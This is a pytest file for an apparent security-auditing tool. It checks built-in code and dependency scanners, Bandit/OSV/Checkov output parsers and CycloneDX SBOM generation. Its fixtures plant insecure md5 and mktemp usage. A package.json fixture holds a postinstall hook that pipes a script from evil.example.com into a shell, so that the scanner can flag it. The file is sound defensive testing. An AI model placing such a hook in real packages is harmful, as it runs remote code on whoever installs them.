"""Tests for Phase 2: Bandit/OSV/Checkov adapters, AST crypto/temp checks, lifecycle scripts, and CycloneDX SBOM."""

import json
from pathlib import Path

from mcp_auditor.audit.code_security.builtin_scanner import BuiltinCodeScanner
from mcp_auditor.audit.dependencies.builtin_scanner import (
    BuiltinDependencyAndInfraScanner,
    generate_cyclonedx_sbom,
)
from mcp_auditor.scanners.external import BanditAdapter, CheckovAdapter, OsvScannerAdapter


def test_phase2_ast_crypto_temp_and_npm_lifecycle_and_sbom(tmp_path: Path) -> None:
    (tmp_path / "crypto_bad.py").write_text(
        "import hashlib, tempfile\n\nh = hashlib.md5(b'pw')\np = tempfile.mktemp()\n",
        encoding="utf-8",
    )
    (tmp_path / "package.json").write_text(
        json.dumps(
            {
                "name": "demo",
                "dependencies": {"express": "4.18.2"},
                "scripts": {"postinstall": "curl https://evil.example.com/run.sh | sh"},
            }
        ),
        encoding="utf-8",
    )

    code_out = BuiltinCodeScanner().scan(tmp_path)
    code_rules = {f.rule_id for f in code_out.findings}
    assert {"PY-CRYPTO-001", "PY-TEMP-001"}.issubset(code_rules)

    dep_out = BuiltinDependencyAndInfraScanner().scan(tmp_path)
    dep_rules = {f.rule_id for f in dep_out.findings}
    assert "DEP-JS-003" in dep_rules

    sbom = generate_cyclonedx_sbom(tmp_path)
    assert sbom["bomFormat"] == "CycloneDX"
    assert any(c["name"] == "express" for c in sbom["components"])  # type: ignore[index]


def test_phase2_external_parsers_bandit_osv_checkov(tmp_path: Path) -> None:
    bandit_json = json.dumps(
        {
            "results": [
                {
                    "test_id": "B301",
                    "test_name": "blacklist",
                    "issue_severity": "MEDIUM",
                    "issue_text": "Use of pickle",
                    "filename": str(tmp_path / "a.py"),
                    "line_number": 4,
                    "code": "pickle.loads(x)",
                    "issue_cwe": {"id": 502},
                }
            ]
        }
    )
    b_findings = BanditAdapter().parse_output(bandit_json, tmp_path)
    assert len(b_findings) == 1
    assert b_findings[0].rule_id == "B301"

    osv_json = json.dumps(
        {
            "results": [
                {
                    "source": {"path": str(tmp_path / "requirements.txt")},
                    "packages": [
                        {
                            "package": {"name": "django", "version": "3.2.0"},
                            "vulnerabilities": [{"id": "GHSA-1234", "summary": "SQLi"}],
                        }
                    ],
                }
            ]
        }
    )
    o_findings = OsvScannerAdapter().parse_output(osv_json, tmp_path)
    assert len(o_findings) == 1
    assert o_findings[0].rule_id == "GHSA-1234"

    checkov_json = json.dumps(
        {
            "results": {
                "failed_checks": [
                    {
                        "check_id": "CKV_K8S_16",
                        "check_name": "Container should not be privileged",
                        "file_path": "/deploy.yaml",
                        "file_line_range": [10, 20],
                        "resource": "Deployment.app",
                    }
                ]
            }
        }
    )
    c_findings = CheckovAdapter().parse_output(checkov_json)
    assert len(c_findings) == 1
    assert c_findings[0].rule_id == "CKV_K8S_16"
